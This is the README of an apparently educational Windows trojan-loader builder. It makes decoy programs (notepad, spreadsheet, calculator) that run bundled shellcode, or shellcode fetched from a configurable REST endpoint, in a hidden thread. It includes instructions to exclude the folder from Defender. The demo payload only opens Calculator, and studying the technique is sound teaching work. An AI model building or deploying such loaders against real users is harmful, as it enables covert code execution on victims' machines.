# NorthDetect Loader

**Windows Execution & Security Detection Research Tool**
Version 0.2.0 · NorthDetect Development

Language: **English** | [Svenska](README.sv.md)

```text
       N
       |
   \   |   /       N  O  R  T  H  D  E  T  E  C  T
    \  |  /
     \ | /         #      ###   ###  ####  ##### ####
   ---\|/---       #     #   # #   # #   # #     #   #
       o           #     #   # ##### #   # ####  ####
   ---/|\---       #     #   # #   # #   # #     #  #
     / | \         #####  ###  #   # ####  ##### #   #
    /  |  \
   /   |   \       Windows loader - isolated lab only
       |
       S           v0.2.0 | (c) 2026 Jennie Söderlund Lärkfors
```

> [!WARNING]
> **Isolated lab environment only.** NorthDetect Loader builds a program that shows a normal window while hidden code runs in the background. That is the technique a trojan uses. Run it only on systems you own, or on systems where you have written permission. Deceiving someone into running a hidden payload is unauthorized access to a computer, whatever the intention.
>
> The demo payload is harmless: it only opens Calculator. Microsoft Defender still detects it as `Trojan:Win64/Meterpreter.E` in a program that holds it. This tool does not try to evade antivirus, and it is not built to. The program of the release, `Kalkylator.exe`, opens a calculator window of its own and runs shellcode every time it starts: the shellcode of a REST endpoint whose address stands in `endpoint.txt` next to it, or, when no endpoint answers, the demo payload that is in the file.

## Contents

- [Project Overview](#project-overview)
- [Architecture](#architecture)
- [Project Structure](#project-structure)
- [System Requirements](#system-requirements)
- [Installation](#installation)
- [How the Loader Demonstration Works](#how-the-loader-demonstration-works)
- [Command-Line Interface](#command-line-interface)
- [Python argparse](#python-argparse)
- [Verified Benign Usage Examples](#verified-benign-usage-examples)
- [Testing](#testing)
- [Security Considerations](#security-considerations)
- [Limitations](#limitations)
- [Licensing](#licensing)

## Project Overview

NorthDetect Loader is an educational builder. From one C source file it creates a 64-bit Windows program that looks and behaves like an ordinary application: a notepad, a spreadsheet or a calculator. The window works. You can type in it, use its menus, or calculate.

At the same time the program runs a payload (shellcode) in a thread of its own, invisible to the user. Without `--payload` it is the demo payload of this project: Calculator opens and nothing else happens. In an isolated lab, `--payload` can give a payload file of one's own, and `--endpoint` can name a REST endpoint: when the program starts, it reads the endpoint's address from `endpoint.txt` next to itself, asks the endpoint with Windows' own WinHTTP and runs the shellcode from the JSON field `payload`. When no endpoint answers, it runs the demo payload that is in the file. The release holds that one program, `Kalkylator.exe`: changing one line in `endpoint.txt` points it at another endpoint, without a new build.

**What you see.** The program opens its own calculator window, which works, and Windows' own Calculator opens too: that is the payload, run in the background. **Where the payload comes from** depends on the endpoint: with an endpoint answering, the program fetches the shellcode from it; without one, it runs the demo payload that is in the file. The assignment is about the endpoint, so **start the reference endpoint** (`python endpoint_server.py`, see [Installation](#installation)) to see the fetch. The program says nothing about which of the two ran; the line in the endpoint's own window is the only sign.

The programs have the look of a current Windows program: the Windows theme, the system font, an icon of their own, a menu bar whose commands work, and a status bar.

The project was first named **Decoy Loader Lab**. Version 0.1.0 changed the name, the documentation and the package name to NorthDetect Loader. Version 0.2.0 changed the look of the windows and removed the text editor as a third program type. The payload and the way it is started did not change in any version. Version 0.2.0 also has `--endpoint`: the built program fetches the payload from a REST endpoint when it starts, and reads the endpoint's address from `endpoint.txt`. On 2026-12-15 the release went over to one program only, with the calculator as its window; since 2026-12-16 it is `Kalkylator.exe`, and it runs the demo payload in the file when no endpoint answers.

### Components and operating systems

The project has several parts that are easy to mix up:

| Part | What it is | Where it runs |
| --- | --- | --- |
| **The builder** (`build_loader.py`) | A Python script that compiles Windows programs from one C file | On the machine where you build, with Python and MinGW-w64 |
| **The builder's window** | The same builder with a small window where you choose skin, file name, payload and icon. It opens when `build_loader.py` is started without arguments | On the same machines. It needs Tkinter |
| **The reference endpoint** (`endpoint_server.py`) | A small HTTP server on Python's standard library that answers with the demo payload as JSON. It is what the endpoint program talks to | On the build machine or in the lab. It needs Python only |
| **The Windows programs** | What the builder makes: 64-bit Windows programs in three skins, a notepad, a spreadsheet and a calculator. With the demo payload they are `Anteckningar.exe`, `Kalkylark.exe` and `Kalkylator.exe`; the release program is `Kalkylator.exe` built with `--endpoint`. The folder `windows` of the repository holds the same four files as the release package: `Kalkylator.exe`, `endpoint.txt`, `Readme.txt` and `SHA256SUMS` | On Windows only |
| **The endpoint program** (`Kalkylator.exe`) | A program built with `--endpoint`: the calculator window. At every start it reads the address from `endpoint.txt` next to itself, asks that endpoint and runs what comes back; when no endpoint answers, it runs the demo payload that is in the file. Windows' own Calculator opens either way. As shipped the file holds `http://127.0.0.1:8000/payload`. It is the only program in the release | On Windows only. **Not seen running yet:** neither the fetch nor the fallback has run on Windows |
| **Reference programs** (`--reference`) | The same three windows, built without payload: no shellcode and no payload thread. They are used in the examples and for testing the interface | Built anywhere, run on Windows |
| **The interface test** (`ui_probe.exe`) | A small program that starts a reference program and checks its window: title, menus, shortcuts, status bar, icon, layout and scale, and for the calculator its sums | On Windows, together with the reference programs |
| **The Windows workflow** (`.github/workflows/windows-reference.yml`) | A workflow for GitHub Actions: on a Windows runner it runs the tests without payload, both packages with their checksums, and the interface test | On a Windows runner at GitHub. **Ran ten times on 2026-12-15 and twice on 2026-12-16; the last run passed every step.** It starts only by hand |
| **The endpoint workflow** (`.github/workflows/windows-endpoint.yml`) | A second workflow, prepared for the endpoint program | Prepared, not run. Since the fallback exists, it would run the demo payload on the runner if the fetch failed, so it waits for the owner's explicit decision |

What is supported, and what is verified:

| Part | Linux | Windows | macOS |
| --- | --- | --- | --- |
| Builder, command line | Tested and supported | The command line: tested on a GitHub Windows runner (Windows Server 2025). The window: expected to work, not tested | Unknown |
| Payload from a REST endpoint (`--endpoint`), `endpoint.txt` and the reference endpoint | Tested and supported: the build, the tests of the JSON field, base64 and the line of `endpoint.txt` | The tests of the JSON field, base64 and `endpoint.txt`, and the build, passed on a GitHub Windows runner. **The endpoint program itself has not been seen running on Windows:** the owner opened the earlier build, without fallback, on 2026-12-15; the window opened and no Calculator. The second time the endpoint was not running; the cause of the first is not established | Not run |
| Builder's window | Tested on Linux, on a virtual display | Expected to work, not tested | Unknown |
| Banner, colours and help menu of the command line | Tested: the text, the widths 40, 60 and 80, the colour codes in a pseudo-terminal | The text and the colour mode: tested on a GitHub Windows runner. **The colours themselves are not verified:** Windows Terminal, PowerShell and cmd have not been seen | Not run |
| Automated tests (`pytest`) | 76 passed, 3 skipped. The three skipped are the interface tests: they need Windows | 69 passed on a GitHub Windows runner, the three interface tests among them. The ten tests with payload were not run | Not run |
| Building the release packages | Tested and supported | Both packages: tested on a GitHub Windows runner | Not run |
| Windows programs, reference programs and the endpoint program | Cannot run: they are Windows programs | The reference programs, the notepad, the spreadsheet and the calculator, ran on a GitHub Windows runner (Windows Server 2025): window, menus, status bar, icon, layout, About box, and the calculator's sums. The owner started the two demonstration programs with the payload on a Windows machine on 2026-12-15: **both open Calculator.** Nothing else of that run was reported; the builder still makes them, the release does not hold them. The endpoint program: not seen running. The owner opened the earlier build, without fallback, on 2026-12-15; the window opened and no Calculator. The second time the endpoint was not running | Cannot run |
| Interface test | Not applicable | **Passed** on a GitHub Windows runner: 24, 21 and 30 checks, 0 failed, at 96 DPI | Not applicable |
| Windows tests on a GitHub Windows runner | Not applicable | **Ran ten times on 2026-12-15 and twice on 2026-12-16.** The last run, [49767184399](https://github.com/jennie-cyber/northdetect-loader/actions/runs/49767184399) on commit `53e968f`, passed every step with 69 tests. The first run of 2026-12-16 was cancelled: it had started on the previous commit. The reference package's checksums matched and the interface test passed for the three reference programs. The workflow starts only by hand | Not applicable |

Verified compatibility is exactly what these tables say: Linux (Kali) with Python 3.14.10, MinGW-w64 GCC 16 and GNU windres 2.47, and a GitHub Windows runner (Windows Server 2025) with Python 3.14.10, MinGW-w64 GCC 15.2.0 and GNU windres 2.46.0, for everything except the tests with payload, the demonstration programs and the endpoint program. Dependencies and versions are in [System Requirements](#system-requirements), the limits in [Limitations](#limitations), and every single check with its result in [docs/test-matrix.md](docs/test-matrix.md).

### Reference programs without payload

The examples in this README and in the user guide start with the reference version. It has the same window, menus, shortcuts, status bar, icon and scaling as the demonstration programs. It has no shellcode and starts no payload thread, and its file properties say `Reference build: no payload`.

```bash
python3 build_loader.py --skin notes --reference --out dist/Anteckningar-reference.exe
python3 make_release.py --reference
```

The second command makes a package with the three reference programs, the interface test `ui_probe.exe`, a `Readme.txt` and `SHA256SUMS`. The interface test runs on Windows and refuses to start a program that contains a payload:

```text
ui_probe.exe Anteckningar-reference.exe notes
ui_probe.exe Kalkylark-reference.exe sheet
ui_probe.exe Kalkylator-reference.exe calc
```

### Why it was built

The project is a school assignment in a cybersecurity programme with a red team course. The assignment asks for a loader built for education and published on GitHub so that the teacher can test it. The example in the assignment describes a program that looks like something else when you click it, so nothing looks strange, while it is really a loader.

The purpose of this project is to make that idea possible to study safely:

- every step can be read in one C file of about 1150 lines and one Python file of about 640 lines;
- the demo payload is harmless, so the lab shows the mechanism without harming anything;
- the interface can be studied and tested with reference programs that contain no shellcode at all;
- the documentation explains both sides: how the technique works, and how an analyst or a security product recognizes it.

One part of the assignment's example is **not** implemented: entering the computer of the person who clicked and looking at its files. That would make the tool an operational trojan. It is out of scope for this project. [docs/assignment-requirements.md](docs/assignment-requirements.md) compares every requirement with what exists.

### What it teaches

| Knowledge area | Where it appears in the project |
| --- | --- |
| Loaders, decoys and payloads | `src/decoy_loader.c`: the payload thread and the three skins; `src/endpoint_decode.h`: the JSON field, base64 and the line of `endpoint.txt` |
| Windows memory management | `VirtualAlloc`, `VirtualProtect`, `VirtualFree`: allocate, copy, change the protection, execute |
| Threads and processes | `CreateThread` runs the payload while the main thread runs the window |
| Windows API for graphical programs | Window classes, message loop, menus, keyboard shortcuts, status bar, common controls, rich edit control |
| High DPI screens | Application manifest and a scale factor from the screen's DPI |
| The PE file format | The builder compiles a resource file and links a PE32+ program with version information, icon and manifest |
| Static analysis | Hashes, strings, sections and import table of a built program |
| Dynamic analysis | Which processes, threads and memory a running program creates |
| Detection methods | Signature-based, heuristic and behaviour-based detection, with Defender's own observations |
| Testing | Input validation, build tests, checksums, and an interface test that drives a Windows program from outside |
| Build and release hygiene | Version number in one place, release packages, checksums |

### Features

**Builder** (`build_loader.py`, window and command line):

- Choose one of three skins, a notepad, a spreadsheet or a calculator, and a file name. The name must end in `.exe`, be 1 to 40 characters and not be a reserved Windows device name such as `CON` or `NUL`.
- Use the demo payload `src/payload_demo.h`, or your own raw payload file (`.bin`) in the lab. The file's bytes are embedded unchanged.
- With `--endpoint`, build a program that asks a REST endpoint for the shellcode when it starts and runs what comes back. The address you give is the fallback address: the program reads `endpoint.txt` next to itself first. When no endpoint answers, the demo payload in the file runs.
- Build a reference version with `--reference`: the same window without any payload.
- Add your own icon (`.ico`). Without one, the skin's own icon is used.
- Gives every program the application manifest and the version information.
- Compiles with MinGW-w64: the resource file with `windres`, the program with `gcc -O2 -Wall -Wextra -s -mwindows`.
- Errors that the user can fix are reported in plain words, without a traceback.
- Prints a banner with a compass rose, coloured when the terminal allows it, and has a help menu in English, or in Swedish with `--lang sv`.
- Needs no Python package beyond the standard library and Tk.

**Built program** (`src/decoy_loader.c`, with `src/endpoint_decode.h` for the endpoint program):

- A real window with working controls, compiled as a window program, so no console window appears.
- The Windows theme: buttons, scroll bars and the table look like other Windows programs. An application manifest turns it on.
- Sharp at every display scale: sizes follow the screen's DPI.
- An icon for every skin, in the window, in the taskbar and in Explorer.
- A menu bar whose commands work, with keyboard shortcuts.
- A status bar with true information: line, column and character count, the selected row, or the calculator's expression.
- In the calculator skin: a display and twenty keys. The four operations with a decimal comma, C, CE, backspace and sign, and the same keys on the keyboard.
- Windows' own font for text in the window.
- The payload runs in its own thread and starts before the window is created.
- With `--endpoint`: the payload thread reads the address from `endpoint.txt` next to the program (the address from the build when the file is missing or invalid), fetches the shellcode from that REST endpoint with WinHTTP when the program starts, and runs it. When nothing is fetched, the thread runs the demo payload in the file, silently.
- The program writes no files, changes no registry setting, installs nothing that survives a restart and asks for no administrator rights. The endpoint program reads one file, `endpoint.txt`, and opens one connection when it starts. A program built without `--endpoint` reads no file and opens no connection.

**Release packages** (`make_release.py`):

- `python3 make_release.py`: one ZIP with the endpoint program `Kalkylator.exe`, `endpoint.txt`, a `Readme.txt` and `SHA256SUMS`.
- `python3 make_release.py --reference`: one ZIP with the three reference programs, the interface test `ui_probe.exe`, a `Readme.txt` and `SHA256SUMS`.

### NorthDetect Toolkit

NorthDetect Loader is a standalone project. It is not part of NorthDetect Toolkit: the Toolkit does not install, download or run it. The owner has decided that it will later be listed under **Built-in Tools** of the Toolkit, in the category *Security Research & Lab Tools*. That work is paused. The files in `handover/` are an earlier proposal for the Toolkit's catalogue *External Tools*. They are superseded, kept as a record, and must not be applied.

### Documentation

| Document | Contents |
| --- | --- |
| [docs/architecture.md](docs/architecture.md) | Build pipeline, PE file format, memory and threads, window, menus, Windows API, the demo payload |
| [docs/code-walkthrough.md](docs/code-walkthrough.md) | Every function of `build_loader.py`, `src/decoy_loader.c` and `src/endpoint_decode.h`, and what is security relevant in it |
| [docs/detection-analysis.md](docs/detection-analysis.md) | Defender's detection: what is observed, what is confirmed, what is unverified |
| [docs/user-guide.md](docs/user-guide.md) | Building, lab use, analysis steps, Windows checklist, release process |
| [docs/test-matrix.md](docs/test-matrix.md) | Every check for Linux and Windows, with the result and how to run it |
| [docs/test-results.md](docs/test-results.md) | Environment, commands and results of every test that ran |
| [docs/assignment-requirements.md](docs/assignment-requirements.md) | The assignment's requirements with status and verification |
| [docs/release-notes.md](docs/release-notes.md) | Repository description and release notes in English |
| [CHANGELOG.md](CHANGELOG.md) | Version history |
| [SECURITY.md](SECURITY.md) | Security policy, trust boundaries, known detections |

## Architecture

```mermaid
flowchart LR
    skin["Skin, name, payload, icon"] --> builder["build_loader.py"]
    builder --> rc["resource.rc: version information, icon, manifest"]
    rc --> windres["windres"]
    builder --> payload["payload.h: the demo payload or your own bytes; left out for --reference and --endpoint"]
    payload --> gcc["gcc -mwindows, with -DDECOY_NO_PAYLOAD or -DDECOY_ENDPOINT and -lwinhttp"]
    windres --> gcc
    gcc --> exe["PE32+ program, GUI subsystem"]
    exe --> release["make_release.py: ZIP with endpoint.txt, Readme.txt and SHA256SUMS"]
```

The builder writes four files into a temporary folder: `payload.h`, a copy of `src/payload_demo.h` or your payload file as a C array; `app.ico`; `app.manifest`; and `resource.rc`. `windres` compiles the resource file, `gcc` compiles the C file and links the program. With `--reference` the builder leaves `payload.h` out and compiles the same C file with `-DDECOY_NO_PAYLOAD`. With `--endpoint` it leaves `payload.h` out too and compiles with `-DDECOY_ENDPOINT=L"<address>"` and `-lwinhttp`: that address is the fallback in the program, the payload is not. At every start the program reads `endpoint.txt` next to itself first.

Inside the built program, the payload thread and the window run in parallel from the first line of `WinMain`. Details, the PE file format and the Windows API calls: [docs/architecture.md](docs/architecture.md). A walk through the code: [docs/code-walkthrough.md](docs/code-walkthrough.md).

## Project Structure

```text
northdetect-loader/
├── build_loader.py            # The builder: window and command line
├── make_release.py            # Builds the release ZIPs with SHA256SUMS
├── endpoint_server.py         # The reference endpoint: the demo payload as JSON for the endpoint program
├── pytest.ini                 # Test settings: a start without arguments looks in the folder `tests`
├── src/
│   ├── decoy_loader.c         # The built program: window, menus, skins and payload thread
│   ├── payload_demo.h         # The demo payload that opens Calculator, used without --payload
│   ├── endpoint_decode.h      # Reads the JSON field `payload`, base64 and the line of `endpoint.txt` for the endpoint program
│   └── icons/                 # One default icon per skin (.ico)
├── loader.c, payload.h        # Step 1: the simple console loader without a window
├── tests/
│   ├── test_build_loader.py   # The automated tests
│   ├── decode_probe.c         # The JSON field and base64 in plain C, for the tests
│   ├── conftest.py            # Registers the pytest marker `payload`
│   └── ui_probe.c             # The interface test, built as ui_probe.exe
├── handover/                  # An earlier proposal for NorthDetect Toolkit: superseded, kept as a record
├── docs/                      # The documentation in the table above
├── windows/                   # The ready-built endpoint program with endpoint.txt, Readme.txt and SHA256SUMS: the same four files as the release package
├── README.md                  # English (this page)
├── README.sv.md               # Swedish
├── CHANGELOG.md
├── SECURITY.md
├── .gitignore
├── .github/workflows/windows-reference.yml  # Windows tests on a GitHub runner; starts only by hand
└── .github/workflows/windows-endpoint.yml   # Prepared for the endpoint program; not run
```

The ready-built program is kept in version control: it is in `windows/` with `endpoint.txt`, so that the ZIP under **Code** holds everything, see [Installation](#installation). Files you build yourself (`*.exe`, `dist/`) are not.

## System Requirements

| System | Task | Status | Needed |
| --- | --- | --- | --- |
| Linux (Debian, Ubuntu, Kali) | Build | Tested and supported | `python3`, `gcc-mingw-w64-x86-64`, `python3-tk` for the window. No Python package beyond the standard library |
| Windows | Run a built program | The reference programs ran on Windows Server 2025. The demonstration programs, which the builder still makes: started by the owner on a Windows machine on 2026-12-15, both open Calculator. The endpoint program: not seen running. The owner opened the earlier build, without fallback, twice on 2026-12-15; the window opened and no Calculator, the second time with the endpoint not running | Nothing. 64-bit Windows 10 or later. To see the payload come from an endpoint, the reference endpoint needs Python 3, on the same machine or on another machine in the lab |
| Windows | Build and run the automated tests | Tested on a GitHub Windows runner: the 69 tests without payload. Not tested on a Windows 10 or 11 desktop | Python 3.11 or newer with Tk, and MinGW-w64, for example w64devkit or MSYS2. No Python package beyond the standard library |
| macOS | Build | Unknown | MinGW-w64 must be installed separately |

Verified on Linux with Python 3.14.10, MinGW-w64 GCC 16 and GNU windres 2.47. Building was tested on a GitHub Windows runner (Windows Server 2025) with the 69 tests that need no payload; on a Windows desktop and on macOS it is untested. The builder and the reference endpoint need nothing beyond Python's standard library and Tk. The reference programs, which have the same windows as the demonstration programs, ran there. The owner started both demonstration programs with the payload on a Windows machine on 2026-12-15, and both opened Calculator; nothing else of that run was reported. The simple console loader with the same payload ran on Windows on 2026-12-06. The endpoint program has not been seen running anywhere, neither with an endpoint answering nor without one.

## Installation

The builder is a Python script and needs no installation: download the project and run it. The ready-built endpoint program is in the repository itself, in the folder `windows`, with `endpoint.txt`. So the ZIP under **Code** holds everything: the program, the builder with its source, the reference endpoint and the documentation.

### Windows: the ready-built calculator

On the page of the repository, click the green button **Code** and then **Download ZIP**. The ZIP holds one folder, `northdetect-loader-main`. Unpack it and open the folder `windows` in it: it holds `Kalkylator.exe` with `endpoint.txt`.

`Kalkylator.exe` is the calculator. At every start it reads its address from `endpoint.txt`; as shipped the file holds `http://127.0.0.1:8000/payload`. It asks that endpoint for its payload and runs what comes back. When no endpoint answers, it runs the demo payload that is in the file. So its calculator window opens and Windows' Calculator opens, every time.

To see the payload come **from the endpoint**:

1. **Start the reference endpoint**, on the same machine, with Python 3: `python endpoint_server.py`. Leave its window open.
2. **Double-click `Kalkylator.exe`.** Its calculator window opens and works.
3. **Look at both windows.** The endpoint's window shows `[INFO ] 127.0.0.1 GET /payload 200`, and Windows' Calculator opens: that is the payload, fetched from the endpoint and run in the background.

Without the endpoint the same thing happens, except for the line: the payload came from the file. The program itself says nothing about which of the two ran.

**Neither has been seen running on Windows yet.** The owner opened the earlier build, which had no fallback, on 2026-12-15: the window opened and no Calculator. The second time the endpoint was not running.

| File in the folder `windows` | What it is |
| --- | --- |
| `Kalkylator.exe` | The calculator. It reads the address from `endpoint.txt`, asks that endpoint for the payload and runs it; without an answer it runs the demo payload in the file |
| `endpoint.txt` | The address the program asks, one line. As shipped `http://127.0.0.1:8000/payload`; change the line for another endpoint |
| `Readme.txt` | A short text for whoever gets the folder on its own |
| `SHA256SUMS` | The SHA-256 of the program and of `endpoint.txt` as shipped |

Microsoft Defender removes programs that hold the demo payload unless their folder is excluded first. `Kalkylator.exe` holds it: expect the same. So follow step 3 of [Verified Benign Usage Examples](#verified-benign-usage-examples) from its second point: exclude the folder first, then unpack.

In PowerShell, the same download is:

```powershell
curl.exe -L -o northdetect-loader-main.zip https://github.com/jennie-cyber/northdetect-loader/archive/refs/heads/main.zip
```

The same four files are the package `northdetect-loader-0.2.0-win64.zip` on the [release page](https://github.com/jennie-cyber/northdetect-loader/releases/tag/v0.2.0). The release also has `northdetect-loader-0.2.0-reference-win64.zip`: the same three windows without payload, with the interface test `ui_probe.exe`. It contains no shellcode and needs no exclusion in Defender.

### Linux: download the program and install the build tools

Download the program, the builder with its source and its documentation:

```bash
git clone https://github.com/jennie-cyber/northdetect-loader.git
cd northdetect-loader
sudo apt install gcc-mingw-w64-x86-64 python3-tk
```

Or download the same without Git: it is the ZIP under **Code**, so the program is in `windows`.

```bash
wget https://github.com/jennie-cyber/northdetect-loader/archive/refs/heads/main.zip
unzip main.zip
cd northdetect-loader-main/windows
sha256sum -c SHA256SUMS
```

Output:

```text
Kalkylator.exe: OK
endpoint.txt: OK
```

The ZIP under **Code** is made anew at every download, so it has no fixed SHA-256 value of its own. The two `OK` lines show that the program and the address file are the ones the project built.

### Download with the GitHub CLI

The repository is public, so the links above work for everyone, without an account. The GitHub CLI is an alternative that signs in:

```bash
gh release download v0.2.0 -R jennie-cyber/northdetect-loader -p "*.zip"
gh repo clone jennie-cyber/northdetect-loader
```

## How the Loader Demonstration Works

### Concepts: loader, decoy and payload

**Shellcode** is raw machine code. It has no file header, no import table and no start address, so Windows cannot start it as a program.

**A loader** is an ordinary program that makes Windows run shellcode anyway. It takes memory in its own process, copies the shellcode there, marks the memory as executable and starts a thread at that address.

**A decoy** is what the loader shows to the user: a window that looks like a useful program. The idea is that the person who started the file sees what they expected and keeps working, while the payload runs.

**A payload** is the shellcode that does the actual work. In a malicious loader it can be anything. In this project there is one payload, the demo payload, and it starts Calculator.

```mermaid
flowchart LR
    user(["User double-clicks the file"]) --> decoy["Decoy: a working window"]
    user --> loader["Loader: hidden in the same program"]
    loader --> payload["Payload: runs in a thread"]
    payload --> result["Demo payload: Calculator opens"]
```

### What happens when a program starts

A program built without `--endpoint` does two things at once:

1. **The payload runs first**, in a thread of its own:
   1. `VirtualAlloc` asks Windows for memory that may be read and written.
   2. `CopyMemory` copies the payload into that memory.
   3. `VirtualProtect` changes the memory so that it may be read and executed. The memory is never writable and executable at the same time.
   4. The payload is called like a function and starts to run.
   5. If the payload returns, `VirtualFree` releases the memory. The demo payload ends its own thread instead, so its memory stays until the program ends.
2. **The window opens** and stays until the user closes it: a menu bar, the content of the skin, and a status bar. Closing the window ends the program.

A reference program does only the second thing. An endpoint program does the first thing with bytes it fetches when it starts; if nothing is fetched, with the demo payload in the file, silently. See [What the endpoint program does when it starts](#what-the-endpoint-program-does-when-it-starts).

The program's own code never starts a program: its import table has no `WinExec`, no `CreateProcess` and no `ShellExecute`. Calculator is started by the shellcode itself, which looks up `WinExec` at run time. In each of the two programs `calc.exe` occurs once, inside the 296 bytes of the payload. The same holds for the endpoint program: its own code starts no program. `calc.exe` occurs once in it too, inside the demo payload it holds as fallback.

```mermaid
flowchart TD
    start["Program starts"] --> thread["Payload thread starts"]
    start --> window["Main thread creates the window"]
    thread --> a["1 VirtualAlloc: read and write"]
    a --> b["2 CopyMemory: payload into memory"]
    b --> c["3 VirtualProtect: read and execute"]
    c --> d["4 Payload runs: Calculator opens"]
    d --> e["5 Payload ends its thread; memory stays until the program ends"]
    window --> loop["Message loop: window stays open"]
```

### The three skins

The builder gives every skin a working window. The release holds the endpoint program only, with the calculator skin; see example 4.

| Skin | File | Window | What works |
| --- | --- | --- | --- |
| `notes` | `Anteckningar.exe` | A text field | Type multi-line text. Menus **Arkiv**, **Redigera**, **Visa** and **Hjälp**; shortcuts Ctrl+N, Ctrl+Z, Ctrl+X, Ctrl+C, Ctrl+V and Ctrl+A. The status bar shows line, column and number of characters |
| `sheet` | `Kalkylark.exe` | Name box, formula bar and table | Click a row: the formula bar and the status bar show it. **Kopiera rad** (Ctrl+C) copies the row to the clipboard. Menus **Arkiv**, **Redigera**, **Visa** and **Hjälp** |
| `calc` | `Kalkylator.exe` | A display and twenty keys | The four operations with a decimal comma, C, CE, backspace and sign; the same keys on the keyboard. Menus **Arkiv**, **Redigera** (Kopiera resultat), **Visa** and **Hjälp**. The status bar shows the expression |

All menu commands do what they say. Nothing opens or saves a file. **Hjälp → Om** says what the program is: a training demo from NorthDetect Loader.

The skin `sheet` resembles a program from an office suite, and the calculator resembles a pocket calculator. Neither uses Microsoft's names, icons or logos: the calculator is called `Kalkylator`, not Windows' `Kalkylatorn`, and has an icon of its own. The file's version information carries the skin's name, for example `Anteckningar`, as file description and product name.

## Command-Line Interface

The builder is `build_loader.py`. Started without arguments, it opens its window. With arguments, it builds one program and reports the result on the command line.

```bash
python3 build_loader.py --skin notes --out dist/Anteckningar.exe       # the notepad
python3 build_loader.py --skin sheet --out dist/Kalkylark.exe          # the spreadsheet
python3 build_loader.py --skin calc --out dist/Kalkylator.exe          # the calculator
python3 build_loader.py --skin notes --reference --out dist/Anteckningar-reference.exe
python3 build_loader.py --skin notes --payload egen.bin --out dist/Egen.exe   # lab only: a payload of your own
python3 build_loader.py --skin notes --endpoint http://127.0.0.1:8000/payload --out dist/Egen.exe   # the program fetches the payload when it starts
python3 build_loader.py                                              # the window
python3 build_loader.py --lang sv --help                             # the help menu in Swedish
python3 build_loader.py --version
```

Every start prints the banner, except `--version`. The texts are English by default and Swedish with `--lang sv`. With `--endpoint`, one line names the fallback address: `[INFO ] Fallback endpoint, used by the program when endpoint.txt next to it is missing or invalid: <address>`. Nothing is fetched at build time, and the built program reads `endpoint.txt` before it uses that address. A successful build prints `[ OK  ] Built <path>`, then the file's size and SHA-256, and ends with exit code 0. A wrong argument, or an error that the user can fix, prints `[FAIL ]` and the message and ends with exit code 2 (with `--lang sv` the prefixes are `[KLART]` and `[FEL  ]`), and nothing is built. The builder has no positional arguments and no subcommands. The programs it builds take no arguments.

## Python argparse

`build_loader.py` uses Python's standard module `argparse` for its command line. The code stands in the function `main()`. These are the lines that matter, unchanged from the source:

```python
    parser = argparse.ArgumentParser(prog=Path(__file__).name, description=help_text(language),
                                     formatter_class=MenuFormatter, epilog=texts["examples"])
    parser.add_argument("--skin", choices=list(SKINS), default="notes", help=texts["skin"])
    parser.add_argument("--out", help=texts["out"])
    parser.add_argument("--payload", help=texts["payload"])
    parser.add_argument("--endpoint", help=texts["endpoint"])
    parser.add_argument("--icon", help=texts["icon"])
    parser.add_argument("--reference", action="store_true", help=texts["reference"])
    parser.add_argument("--lang", choices=list(TEXT), default="en", help=texts["lang"])
    parser.add_argument("--version", action="version", version=f"%(prog)s {__version__}")
    args = parser.parse_args(arguments)
```

The help texts of the arguments come from `TEXT`, a dictionary with one entry per language. They are English by default and Swedish with `--lang sv`: `language_of()` reads `--lang` before the parser is built. The table under [Optional Arguments](#optional-arguments) gives each one in English.

### ArgumentParser

`argparse.ArgumentParser(prog=..., description=..., formatter_class=..., epilog=...)` creates the parser. `prog` is the file's name, so the usage line always says `build_loader.py`. The description is `help_text(language)`: the banner and two sentences about the tool, which argparse prints under the usage line. `MenuFormatter` is a `HelpFormatter` that keeps the banner's lines as they are written; argparse would otherwise join them into one paragraph. The epilog holds the examples and is printed after the options. `%(prog)s` in the line for `--version` stands for the name of the program.

### add_argument()

Every call defines one optional argument. Its keyword arguments are the rules for that argument: `choices` gives the allowed values, `default` gives the value when the argument is missing, `action` says what happens when it is given, and `help` is the text in the help menu. The complete table of arguments and flags is under [Optional Arguments](#optional-arguments).

### parse_args()

`parser.parse_args(arguments)` reads the list of argument strings, applies the rules and returns a namespace: `args.skin`, `args.out`, `args.payload`, `args.endpoint`, `args.icon`, `args.reference` and `args.lang`. `arguments` is `sys.argv[1:]`, or the list given to `main()`. That is how the tests call the command line without starting a new process. A wrong argument makes argparse print the usage and an error line, and end the program with exit code 2.

### Positional Arguments

The builder has none. Every value on the command line belongs to an option, so nothing depends on the order of the arguments.

### Optional Arguments

The program has no short flags of its own. `-h` is the short form of `--help`, which argparse adds to every parser.

| Short flag | Long flag | Description | Data type | Required | Default | Allowed values |
| --- | --- | --- | --- | --- | --- | --- |
|  | `--help` | Shows the help text and ends | flag | no | none |  |
|  | `--skin` | Which program the window looks like | string, a choice | no | `notes` | `notes`, `sheet`, `calc` |
|  | `--out` | Path of the program to build | path | no | The skin's name in the current folder: `Anteckningar.exe`, `Kalkylark.exe` or `Kalkylator.exe`; with `--reference` the same name with `-reference` | A file name that ends in `.exe`, of 1 to 40 characters: a letter or a digit first, then letters, digits, space, `-` and `_`; not a reserved Windows device name |
|  | `--payload` | Raw shellcode in a `.bin` file, for the lab only. Without it the demo payload is used | path | no | `src/payload_demo.h` | A `.bin` file that exists and is not empty: x64 shellcode in raw format that ends its own thread |
|  | `--endpoint` | A REST endpoint that answers with JSON: the shellcode in the field `payload`, in base64. The built program reads the address from `endpoint.txt` next to itself at every start, and uses this address when that file is missing or invalid. When no endpoint answers, the demo payload in the file runs. For the lab only | string, an address | no | none: then `--payload`, or the demo payload | Starts with `http://` or `https://` and has a host and a port that is a number; at most 2048 characters, ASCII only, no whitespace, quotation marks or backslashes; not together with `--payload` or `--reference` |
|  | `--icon` | `.ico` file for the program's icon | path | no | The skin's own icon, `src/icons/<skin>.ico` | A `.ico` file that exists |
|  | `--reference` | Builds the reference version: the same window without payload and shellcode | boolean flag | no | off | on, off |
|  | `--lang` | Language of the help menu and the messages | string, a choice | no | `en` | `en`, `sv` |
|  | `--version` | Shows the version number and ends | flag | no | none |  |

### Boolean Flags

`--reference` is a boolean flag. `action="store_true"` gives it the value `False` when it is missing and `True` when it is given. It takes no value: `--reference` alone is the whole argument. `--version` is a flag too, with `action="version"`: it prints the version and ends the program with exit code 0.

### Default Values

A default makes an argument optional. `--skin` has `default="notes"`. `--reference` is `False` by the rules of `store_true`. The other arguments get their default in `main()`, after `parse_args()`, because the default of `--out` depends on the skin:

```python
        default = DEFAULT_NAMES[args.skin]
        if args.reference:
            default = f"{Path(default).stem}-reference.exe"
        output = Path(args.out or default)
```

